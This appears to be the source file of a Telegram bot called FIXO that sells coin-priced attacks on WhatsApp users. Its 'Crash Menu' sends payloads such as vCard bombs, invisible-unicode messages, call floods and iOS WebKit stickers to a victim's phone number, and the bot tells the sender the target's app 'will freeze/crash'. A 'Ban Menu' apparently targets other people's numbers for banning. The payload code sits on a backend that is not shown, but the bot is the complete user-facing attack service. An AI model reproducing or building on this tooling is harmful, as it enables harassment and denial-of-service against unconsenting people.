'use strict';
const { Bot, InlineKeyboard } = require('grammy');

function createTelegramBot({ token, controlUrl, controlToken, tenantManager, economy, deleteAfter = true }) {
  const bot = new Bot(token);
  const APP = 'FIXO';
  
  const OWNER_ID = process.env.OWNER_ID;
  const TG_CHANNEL = process.env.TG_CHANNEL;
  const WA_CHANNEL = process.env.WA_CHANNEL;
  const MENU_IMAGE_URL = process.env.MENU_IMAGE_URL || 'https://files.catbox.moe/1beytn.png'; 

  const rateBuckets = new Map();
  const RATE_LIMIT = 12;
  const RATE_WINDOW = 10_000;

  const rateLimited = id => {
    const now = Date.now();
    let b = rateBuckets.get(id);
    if (!b || now > b.resetAt) { b = { count: 0, resetAt: now + RATE_WINDOW }; rateBuckets.set(id, b); }
    b.count++;
    return b.count > RATE_LIMIT;
  };

  const api = async (tgId, path, opts = {}) => {
    const res = await fetch(`${controlUrl}${path}`, {
      ...opts,
      headers: {
        'authorization': `Bearer ${controlToken}`,
        'x-tenant': String(tgId),
        'content-type': 'application/json',
        ...(opts.headers || {})
      }
    });
    return res.json();
  };

  const requireTenant = ctx => {
    const t = tenantManager.get(ctx.from.id);
    if (!t) { 
      if (ctx.callbackQuery) ctx.answerCallbackQuery({ text: 'not registered. /register <phone>', show_alert: true });
      else ctx.reply('not registered. /register <phone>'); 
      return null; 
    }
    if (!t.pb) { 
      if (ctx.callbackQuery) ctx.answerCallbackQuery({ text: 'session starting…', show_alert: true });
      else ctx.reply('session starting… try again in a few seconds'); 
      return null; 
    }
    if (t.status !== 'connected') {
      const msg = `WhatsApp not connected yet (status: ${t.status}).\n` + (t.pairingCode ? `pairing code: ${t.pairingCode}` : 'wait or /regencode');
      if (ctx.callbackQuery) ctx.answerCallbackQuery({ text: msg, show_alert: true });
      else ctx.reply(msg);
      return null;
    }
    return t;
  };

  // ── HELPER: DEDUCT COINS (WITH OWNER BYPASS) ──
  const chargeUser = async (ctx, featureName) => {
    // ඔව්නර්ට් කොයින් කැපෙන්නේ නෑ
    if (String(ctx.from.id) === OWNER_ID) return true;

    const user = economy.getUser(ctx.from.id);
    if (user.coins < 20) {
      const msg = `❌ Not enough coins! You need 20 coins for ${featureName}.\nYour balance: ${user.coins}\n\nGo to main menu to buy coins or refer friends.`;
      if (ctx.callbackQuery) await ctx.answerCallbackQuery({ text: msg, show_alert: true });
      else await ctx.reply(msg);
      return false;
    }
    await economy.deductCoins(ctx.from.id, 20);
    return true;
  };

  // ── FORCE JOIN MIDDLEWARE ──
  bot.use(async (ctx, next) => {
    if (!ctx.from) return;
    if (rateLimited(ctx.from.id)) return;

    if (String(ctx.from.id) === OWNER_ID) return next();
    if (ctx.callbackQuery?.data === 'check_join') return next();

    try {
      if (TG_CHANNEL) {
        const member = await ctx.api.getChatMember(TG_CHANNEL, ctx.from.id);
        if (!['member', 'administrator', 'creator'].includes(member.status)) {
          return sendJoinPrompt(ctx);
        }
      }
    } catch (e) {
      console.error(`[TG-CHECK] Error:`, e.message);
      return sendJoinPrompt(ctx);
    }

    await next();
  });

  const sendJoinPrompt = async (ctx) => {
    const keyboard = new InlineKeyboard()
      .url('📢 Join Telegram Channel', `https://t.me/${TG_CHANNEL.replace('@', '')}`)
      .row();
    if (WA_CHANNEL) keyboard.url('💬 Join WhatsApp Channel', WA_CHANNEL).row();
    keyboard.text('✅ Verify', 'check_join');

    const text = '⚠️ *Access Denied*\n\nYou must join our channels to use this bot.\n\n1. Join Telegram Channel\n2. Join WhatsApp Channel (optional)\n\nClick Verify once done.';
    const opts = { parse_mode: 'Markdown', reply_markup: keyboard };

    if (ctx.callbackQuery) {
      await ctx.editMessageText(text, opts);
      await ctx.answerCallbackQuery();
    } else {
      await ctx.reply(text, opts);
    }
  };

  bot.callbackQuery('check_join', async ctx => {
    try {
      const member = await ctx.api.getChatMember(TG_CHANNEL, ctx.from.id);
      if (['member', 'administrator', 'creator'].includes(member.status)) {
        await ctx.editMessageText('✅ *Verified!*\n\nYou can now use the bot. Send /start to begin.', { parse_mode: 'Markdown' });
        await ctx.answerCallbackQuery('Verified!');
      } else {
        await ctx.answerCallbackQuery({ text: '❌ You haven\'t joined the Telegram channel yet!', show_alert: true });
      }
    } catch (e) {
      await ctx.answerCallbackQuery({ text: '❌ Error verifying. Make sure you joined.', show_alert: true });
    }
  });

  // ── MAIN MENU ──
  bot.command('start', async ctx => {
    const refId = ctx.match.trim();
    const user = economy.getUser(ctx.from.id);
    
    if (refId && refId.startsWith('ref_')) {
      const referrer = refId.replace('ref_', '');
      const success = await economy.handleReferral(ctx.from.id, referrer);
      if (success) {
        await ctx.reply(`🎉 You were referred by someone! They got +20 coins.`);
      }
    }
    
    await economy.markStarted(ctx.from.id);
    const t = tenantManager.get(ctx.from.id);
    
    const keyboard = new InlineKeyboard()
      .text('🔗 Pair / Register', 'menu_register')
      .text('📊 Status', 'menu_status')
      .row()
      .text('🛡️ Ban Menu (20c)', 'menu_ban')
      .text('💣 Crash Menu (20c)', 'menu_lock')
      .row()
      .text('💰 Wallet & Referral', 'menu_balance')
      .text('📖 Help', 'menu_help')
      .row()
      .text('❌ Close', 'cancel');

    let caption = `👋 *Welcome to ${APP}* 👋\n\n`;
    
    if (String(ctx.from.id) === OWNER_ID) {
      caption += `🪙 *Your Coins:* Unlimited (Owner)\n`;
    } else {
      caption += `🪙 *Your Coins:* ${user.coins}\n`;
    }
    
    if (t) {
      const state = t.status === 'connected'
        ? `✅ Connected (${t.phone})`
        : `⏳ ${t.status}${t.pairingCode ? ` — code: ${t.pairingCode}` : ''}`;
      caption += `📱 *Your WhatsApp:* ${state}\n\n`;
    } else {
      caption += `⚠️ You are not registered yet.\nClick *Pair / Register* to link your WhatsApp account.\n\n`;
    }
    caption += `Select an option below:`;

    try {
      await ctx.replyWithPhoto(MENU_IMAGE_URL, {
        caption,
        parse_mode: 'Markdown',
        reply_markup: keyboard
      });
    } catch (e) {
      await ctx.reply(caption, { parse_mode: 'Markdown', reply_markup: keyboard });
    }
  });

  // ── BALANCE & REFERRAL MENU ──
  bot.callbackQuery('menu_balance', async ctx => {
    const user = economy.getUser(ctx.from.id);
    const botInfo = await ctx.api.getMe();
    const refLink = `https://t.me/${botInfo.username}?start=ref_${ctx.from.id}`;
    
    let coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited (Owner)' : user.coins;
    
    const text = `💰 *Your Wallet*\n\n` +
      `Coins: *${coinText}*\n` +
      `Referrals: *${user.refs}*\n\n` +
      `🔗 *Your Referral Link:*\n\`${refLink}\`\n\n` +
      `Invite friends to get +20 coins per person!`;

    const keyboard = new InlineKeyboard();
    if (String(ctx.from.id) !== OWNER_ID) {
      keyboard.text('💳 Buy Coins', 'buy_coins').row();
    }
    keyboard.text('🔙 Back', 'menu_start');

    await ctx.editMessageCaption({
      caption: text,
      parse_mode: 'Markdown',
      reply_markup: keyboard
    });
    await ctx.answerCallbackQuery();
  });

  // ── BUY COINS ──
  bot.callbackQuery('buy_coins', async ctx => {
    const user = economy.getUser(ctx.from.id);
    const username = ctx.from.username ? `@${ctx.from.username}` : 'No username';
    
    if (OWNER_ID) {
      await ctx.api.sendMessage(OWNER_ID, 
        `🔔 *Coin Purchase Request*\n\n` +
        `User: ${ctx.from.first_name} (${username})\n` +
        `ID: \`${ctx.from.id}\`\n` +
        `Current Coins: ${user.coins}\n\n` +
        `Reply with:\n\`/addcoins ${ctx.from.id} <amount>\``,
        { parse_mode: 'Markdown' }
      ).catch(() => {});
    }
    
    await ctx.answerCallbackQuery({ text: 'Request sent to Admin! They will contact you soon.', show_alert: true });
  });

  // ── ADMIN ADD COINS ──
  bot.command('addcoins', async ctx => {
    if (String(ctx.from.id) !== OWNER_ID) return;
    const parts = ctx.match.trim().split(/\s+/);
    if (parts.length < 2) return ctx.reply('usage: /addcoins <user_id> <amount>');
    const target = parts[0];
    const amount = parseInt(parts[1]);
    if (isNaN(amount)) return ctx.reply('invalid amount');
    
    await economy.addCoins(target, amount);
    await ctx.reply(`✅ Added ${amount} coins to ${target}.`);
    try { await ctx.api.sendMessage(target, `🎉 Admin added ${amount} coins to your balance!`); } catch {}
  });

  // ── LOCK / CRASH COMMANDS ──
  bot.command('lock', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const jid = ctx.match.trim();
    if (!jid) return ctx.reply('usage: /lock <phone>\nexample: /lock 94771234567');
    
    const charged = await chargeUser(ctx, 'Lock Feature');
    if (!charged) return;

    const keyboard = new InlineKeyboard()
      .text('📱 Android', `os:android:${jid}`)
      .text('🍎 iOS (Apple)', `os:ios:${jid}`)
      .row()
      .text('❌ Cancel', `cancel`);
      
    await ctx.reply(`Select target OS for ${jid}:`, { reply_markup: keyboard });
  });

  bot.command('lockandroid', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const jid = ctx.match.trim();
    if (!jid) return ctx.reply('usage: /lockandroid <phone>');
    
    const charged = await chargeUser(ctx, 'Android Lock');
    if (!charged) return;
    
    const keyboard = new InlineKeyboard()
      .text('Invisible Quote', `exec:invis_quote:${jid}`)
      .text('Invisible Unicode', `exec:invis_unicode:${jid}`)
      .row()
      .text('Protocol Sync', `exec:invis_proto:${jid}`)
      .text('Metadata Crash', `exec:invis_meta:${jid}`)
      .row()
      .text('vCard Bomb', `exec:vcard:${jid}`)
      .text('Poll Bomb', `exec:poll:${jid}`)
      .row()
      .text('Overflow', `exec:overflow:${jid}`)
      .text('Call Flood', `exec:call:${jid}`);
      
    await ctx.reply(`Selected Android for ${jid}. Choose payload:`, { reply_markup: keyboard });
  });

  bot.command('lockios', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const jid = ctx.match.trim();
    if (!jid) return ctx.reply('usage: /lockios <phone>');
    
    const charged = await chargeUser(ctx, 'iOS Lock');
    if (!charged) return;
    
    const keyboard = new InlineKeyboard()
      .text('Invisible Quote', `exec:invis_quote:${jid}`)
      .text('Invisible Unicode', `exec:invis_unicode:${jid}`)
      .row()
      .text('Apple Maps', `exec:ios_map:${jid}`)
      .text('Mention Bomb', `exec:ios_mention:${jid}`)
      .row()
      .text('WebKit Sticker', `exec:ios_sticker:${jid}`)
      .text('PTT Audio', `exec:ios_ptt:${jid}`)
      .row()
      .text('Call Flood', `exec:call:${jid}`);
      
    await ctx.reply(`Selected iOS for ${jid}. Choose payload:`, { reply_markup: keyboard });
  });

  bot.callbackQuery(/^os:(android|ios):(.+)$/, async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const [, os, jid] = ctx.match;
    
    const keyboard = new InlineKeyboard();
    if (os === 'android') {
      keyboard
        .text('Invisible Quote', `exec:invis_quote:${jid}`)
        .text('Invisible Unicode', `exec:invis_unicode:${jid}`)
        .row()
        .text('Protocol Sync', `exec:invis_proto:${jid}`)
        .text('Metadata Crash', `exec:invis_meta:${jid}`)
        .row()
        .text('vCard Bomb', `exec:vcard:${jid}`)
        .text('Poll Bomb', `exec:poll:${jid}`)
        .row()
        .text('Overflow', `exec:overflow:${jid}`)
        .text('Call Flood', `exec:call:${jid}`);
    } else {
      keyboard
        .text('Invisible Quote', `exec:invis_quote:${jid}`)
        .text('Invisible Unicode', `exec:invis_unicode:${jid}`)
        .row()
        .text('Apple Maps', `exec:ios_map:${jid}`)
        .text('Mention Bomb', `exec:ios_mention:${jid}`)
        .row()
        .text('WebKit Sticker', `exec:ios_sticker:${jid}`)
        .text('PTT Audio', `exec:ios_ptt:${jid}`)
        .row()
        .text('Call Flood', `exec:call:${jid}`);
    }
    keyboard.row().text('🔙 Back', `lock_menu_back:${jid}`);
    
    await ctx.editMessageText(`Selected ${os.toUpperCase()}. Choose payload type:`, { reply_markup: keyboard });
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery(/^exec:(.+):(.+)$/, async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const [, type, jid] = ctx.match;
    
    await ctx.answerCallbackQuery('Sending payload...');
    await ctx.editMessageText(`Sending ${type.toUpperCase()} crash payload to ${jid}...`);
    
    const r = await api(ctx.from.id, '/lock', {
      method: 'POST',
      body: JSON.stringify({ jid, type })
    });

    if (r.ok) {
      const user = economy.getUser(ctx.from.id);
      const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : `${user.coins} coins`;
      await ctx.editMessageText(`✅ Sent ${type.toUpperCase()} payload to ${jid}\n\nTarget's WhatsApp will freeze/crash.\n💰 Balance: ${coinText}`);
    } else {
      if (String(ctx.from.id) !== OWNER_ID) {
        await economy.addCoins(ctx.from.id, 20);
        const user = economy.getUser(ctx.from.id);
        await ctx.editMessageText(`❌ Failed: ${r.error || 'unknown error'}\n\n💰 Refunded 20 coins. Balance: ${user.coins}`);
      } else {
        await ctx.editMessageText(`❌ Failed: ${r.error || 'unknown error'}\n\n💰 Owner bypass: No charge.`);
      }
    }
  });

  bot.callbackQuery(/^lock_menu_back:(.+)$/, async ctx => {
    const jid = ctx.match[1];
    const keyboard = new InlineKeyboard()
      .text('📱 Android', `os:android:${jid}`)
      .text('🍎 iOS (Apple)', `os:ios:${jid}`)
      .row()
      .text('❌ Cancel', 'cancel');
    await ctx.editMessageText(`Select target OS for ${jid}:`, { reply_markup: keyboard });
    await ctx.answerCallbackQuery();
  });

  // ── OTHER MENUS ──
  bot.callbackQuery('menu_register', async ctx => {
    await ctx.editMessageCaption({
      caption: `🔗 *Register WhatsApp*\n\nSend:\n\`/register 94771234567\`\n\nReplace with your number (no +, no spaces).`,
      parse_mode: 'Markdown',
      reply_markup: new InlineKeyboard().text('🔙 Back', 'menu_start')
    });
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('menu_status', async ctx => {
    const t = tenantManager.get(ctx.from.id);
    if (!t) {
      await ctx.answerCallbackQuery({ text: 'Not registered yet!', show_alert: true });
      return;
    }
    const s = await api(ctx.from.id, '/status').catch(() => null);
    const user = economy.getUser(ctx.from.id);
    const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : user.coins;
    
    let text = `📊 *Your Status*\n\n📱 Phone: ${t.phone}\n💰 Coins: ${coinText}\n`;
    if (s && !s.error) {
      text += `🟢 WA Status: ${s.wa_status}\n🚫 Banned JIDs: ${s.banned}\n📵 Banned Nums: ${s.banned_numbers}\n⚙️ Flagged: ${s.flagged}`;
    } else {
      text += `🟢 WA Status: ${t.status}`;
    }
    
    await ctx.editMessageCaption({
      caption: text,
      parse_mode: 'Markdown',
      reply_markup: new InlineKeyboard().text('🔙 Back', 'menu_start')
    });
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('menu_ban', async ctx => {
    await ctx.editMessageCaption({
      caption: `🛡️ *Ban Menu (Cost: 20 Coins)*\n\n*Commands:*\n\`/banvariant 94771234567\` (Ban single)\n\`/ban 94771234567 94779876543\` (Pair Ban)\n\`/unbanall 94771234567\` (Unban)`,
      parse_mode: 'Markdown',
      reply_markup: new InlineKeyboard().text('🔙 Back', 'menu_start')
    });
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('menu_lock', async ctx => {
    await ctx.editMessageCaption({
      caption: `💣 *Crash Menu (Cost: 20 Coins)*\n\n*Commands:*\n\`/lock 94771234567\` (Android/iOS Buttons)\n\`/lockandroid 94771234567\` (Android bugs)\n\`/lockios 94771234567\` (iOS bugs)`,
      parse_mode: 'Markdown',
      reply_markup: new InlineKeyboard().text('🔙 Back', 'menu_start')
    });
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('menu_help', async ctx => {
    await ctx.deleteMessage().catch(() => {});
    await ctx.reply('/help');
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('menu_start', async ctx => {
    await ctx.deleteMessage().catch(() => {});
    await ctx.reply('/start');
    await ctx.answerCallbackQuery();
  });

  bot.callbackQuery('cancel', async ctx => {
    await ctx.deleteMessage().catch(() => {});
    await ctx.answerCallbackQuery('Closed');
  });

  // ── ORIGINAL COMMANDS ──
  bot.command('help', async ctx => {
    const helpText = `
📖 *${APP} BOT - USER GUIDE* 📖

*🪙 Coin System:*
• You start with 60 coins.
• *Every action* (Ban, Lock, Crash) costs 20 coins.
• Refer friends: /start gives them a link. You get +20 coins per friend.
• Need more? Open /start menu → Wallet → Buy Coins.

*1️⃣ How to Register (Pair)*
• Send: \`/register 94771234567\`
• Enter the pairing code in WhatsApp → Linked Devices.

*2️⃣ How to Ban someone (Cost: 20c)*
• Single Ban: \`/banvariant 94771234567\`
• Pair Ban: \`/ban 94771234567 94779876543\`
• Unban: \`/unbanall 94771234567\`

*3️⃣ How to Crash / Lock (Cost: 20c)*
• Option A: \`/lock 94771234567\` (Select OS)
• Option B: \`/lockandroid 94771234567\`
• Option C: \`/lockios 94771234567\`

*4️⃣ Other Tools (Free)*
• Balance: /start menu
• Find user: \`/find name\`

⚠️ *Note:* Do not spam crash payloads or your WhatsApp number might get banned.
    `;
    await ctx.reply(helpText, { parse_mode: 'Markdown' });
  });

  bot.command('id', ctx => ctx.reply(String(ctx.from.id)));

  bot.command('register', async ctx => {
    const phone = (ctx.match.trim() || '').replace(/\D/g, '');
    if (!phone || phone.length < 8) {
      return ctx.reply('usage: /register <phone in E.164 without +>\nexample: /register 94771234567');
    }
    if (tenantManager.get(ctx.from.id)) {
      return ctx.reply('already registered. /unregister first to re-pair.');
    }
    try {
      await ctx.reply(`creating your WhatsApp session for +${phone}…\nyou will get a pairing code here in a few seconds.`);
      await tenantManager.create(ctx.from.id, phone);
    } catch (e) {
      await ctx.reply(`register failed: ${e.message}`);
    }
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  bot.command('regencode', async ctx => {
    const t = tenantManager.get(ctx.from.id);
    if (!t) return ctx.reply('not registered. /register <phone>');
    if (t.status === 'connected') return ctx.reply('already connected');
    if (!t.sock) return ctx.reply('session not ready yet, try again in a few seconds');
    try {
      const code = await t.sock.requestPairingCode(t.phone);
      t.pairingCode = code;
      t.status = 'pending_pair';
      await ctx.reply(
        `🔑 new pairing code\n\n\`${code}\`\n\n` +
        `WhatsApp → Settings → Linked Devices → Link with phone number\n\n` +
        `expires ~60s.`,
        { parse_mode: 'Markdown' }
      );
    } catch (e) {
      await ctx.reply(`regen failed: ${e.message}`);
    }
  });

  bot.command('unregister', async ctx => {
    if (!tenantManager.get(ctx.from.id)) return ctx.reply('not registered');
    await ctx.reply('removing your account and WhatsApp session…');
    await tenantManager.remove(ctx.from.id);
    await ctx.reply('✅ unregistered. all your data removed.');
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  bot.command('status', async ctx => {
    const t = tenantManager.get(ctx.from.id);
    if (!t) return ctx.reply('not registered. /register <phone>');
    const s = await api(ctx.from.id, '/status').catch(() => null);
    const user = economy.getUser(ctx.from.id);
    const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : user.coins;
    
    if (!s || s.error) {
      return ctx.reply(`phone: ${t.phone}\nwa: ${t.status}\ncoins: ${coinText}${t.pairingCode ? `\ncode: ${t.pairingCode}` : ''}`);
    }
    await ctx.reply(
      `${APP}\nphone: ${t.phone}\nwa: ${s.wa_status}\n` +
      `banned jids: ${s.banned}\nbanned numbers: ${s.banned_numbers}\n` +
      `flagged: ${s.flagged}\npairs: ${s.pairs}\ncoins: ${coinText}`
    );
  });

  bot.command('numbers', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const { numbers } = await api(ctx.from.id, '/numbers');
    if (!numbers.length) return ctx.reply('no banned numbers');
    await ctx.reply(numbers.join('\n'));
  });

  bot.command('flagged', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const { flagged } = await api(ctx.from.id, '/flagged');
    await ctx.reply(flagged.length ? flagged.join('\n') : 'none');
  });

  bot.command('pairs', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const { pairs } = await api(ctx.from.id, '/pairs');
    if (!pairs.length) return ctx.reply('none');
    await ctx.reply(pairs.slice(-20).map(p =>
      `${p.a} ↔ ${p.b || '(solo)'} [${p.reason}]`
    ).join('\n'));
  });

  bot.command('seen', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const { seen } = await api(ctx.from.id, '/seen');
    if (!seen.length) return ctx.reply('no contacts yet');
    await ctx.reply(seen.slice(-30).map(([j, n]) => `${n || '-'} → ${j}`).join('\n'));
  });

  bot.command('find', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const q = ctx.match.trim();
    if (!q) return ctx.reply('usage: /find <name>');
    const { matches } = await api(ctx.from.id, `/lookup?q=${encodeURIComponent(q)}`);
    if (!matches.length) return ctx.reply('no match');
    const lines = [];
    for (const m of matches) {
      lines.push(`${m.name || '-'} → ${m.jid}${m.banned ? ' [BANNED]' : ''}`);
      if (m.variants.length > 1) {
        for (const v of m.variants) if (v !== m.jid) lines.push(`  alias: ${v}`);
      }
    }
    await ctx.reply(lines.join('\n'));
  });

  bot.command('resolve', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const input = ctx.match.trim();
    if (!input) return ctx.reply('usage: /resolve <phone|jid>');
    const r = await api(ctx.from.id, `/resolve?input=${encodeURIComponent(input)}`);
    if (!r.forms || !r.forms.length) return ctx.reply('could not resolve');
    const lines = [
      `input: ${r.input}`,
      `digits: ${r.digits || '-'}`,
      `number banned: ${r.number_banned ? 'YES' : 'no'}`,
      `forms:`
    ];
    for (const f of r.forms) {
      const b = t.pb.isBanned(f) ? ' [BANNED]' : '';
      lines.push(`  ${f}${b}`);
    }
    await ctx.reply(lines.join('\n'));
  });

  bot.command('ban', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const parts = ctx.match.trim().split(/\s+/);
    if (parts.length < 2) return ctx.reply('usage: /ban <phone|jid> <phone|jid> [reason]');
    
    const charged = await chargeUser(ctx, 'Pair Ban');
    if (!charged) return;

    const [a, b, ...rest] = parts;
    const r = await api(ctx.from.id, '/ban', {
      method: 'POST',
      body: JSON.stringify({ a, b, reason: rest.join(' ') || 'telegram' })
    });
    
    if (r.a_forms) {
      const user = economy.getUser(ctx.from.id);
      const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : `${user.coins} coins`;
      await ctx.reply(
        `${APP}: banned\n` +
        `a: ${r.a_digits || '?'} (${r.a_forms.length} forms)\n` +
        `b: ${r.b_digits || '?'} (${r.b_forms.length} forms)\n` +
        `💰 Balance: ${coinText}`
      );
    } else {
      if (String(ctx.from.id) !== OWNER_ID) {
        await economy.addCoins(ctx.from.id, 20);
        await ctx.reply(`ban failed: ${r.error || 'invalid'}\n💰 Refunded 20 coins.`);
      } else {
        await ctx.reply(`ban failed: ${r.error || 'invalid'}\n💰 Owner bypass: No charge.`);
      }
    }
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  bot.command('banvariant', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const parts = ctx.match.trim().split(/\s+/);
    if (!parts[0]) return ctx.reply('usage: /banvariant <phone|jid> [reason]');

    const charged = await chargeUser(ctx, 'Single Ban');
    if (!charged) return;

    const [jid, ...rest] = parts;
    const r = await api(ctx.from.id, '/ban-variants', {
      method: 'POST',
      body: JSON.stringify({ jid, reason: rest.join(' ') || 'telegram' })
    });
    
    if (r.ok) {
      const user = economy.getUser(ctx.from.id);
      const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : `${user.coins} coins`;
      const lines = [`${APP}: banned`];
      if (r.digits) lines.push(`number: ${r.digits}`);
      if (r.banned.length) lines.push(`forms: ${r.banned.join(', ')}`);
      lines.push(`💰 Balance: ${coinText}`);
      await ctx.reply(lines.join('\n'));
    } else {
      if (String(ctx.from.id) !== OWNER_ID) {
        await economy.addCoins(ctx.from.id, 20);
        await ctx.reply(`nothing new: ${r.error || 'already banned or unresolved'}\n💰 Refunded 20 coins.`);
      } else {
        await ctx.reply(`nothing new: ${r.error || 'already banned or unresolved'}\n💰 Owner bypass: No charge.`);
      }
    }
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  bot.command('unban', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const jid = ctx.match.trim();
    if (!jid) return ctx.reply('usage: /unban <jid>');
    const r = await api(ctx.from.id, '/unban', { method: 'POST', body: JSON.stringify({ jid }) });
    await ctx.reply(r.ok ? `${APP}: unbanned ${r.unbanned.join(', ')}` : 'not found');
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  bot.command('unbanall', async ctx => {
    const t = requireTenant(ctx); if (!t) return;
    const jid = ctx.match.trim();
    if (!jid) return ctx.reply('usage: /unbanall <phone|jid>');

    const charged = await chargeUser(ctx, 'Unban All');
    if (!charged) return;

    const r = await api(ctx.from.id, '/unban', {
      method: 'POST',
      body: JSON.stringify({ jid, all: true })
    });
    
    if (r.ok) {
      const user = economy.getUser(ctx.from.id);
      const coinText = String(ctx.from.id) === OWNER_ID ? 'Unlimited' : `${user.coins} coins`;
      await ctx.reply(`${APP}: unbanned\n${r.unbanned.join('\n')}\n💰 Balance: ${coinText}`);
    } else {
      if (String(ctx.from.id) !== OWNER_ID) {
        await economy.addCoins(ctx.from.id, 20);
        await ctx.reply(`not found\n💰 Refunded 20 coins.`);
      } else {
        await ctx.reply(`not found\n💰 Owner bypass: No charge.`);
      }
    }
    if (deleteAfter) await ctx.deleteMessage().catch(() => {});
  });

  return bot;
}

module.exports = { createTelegramBot };
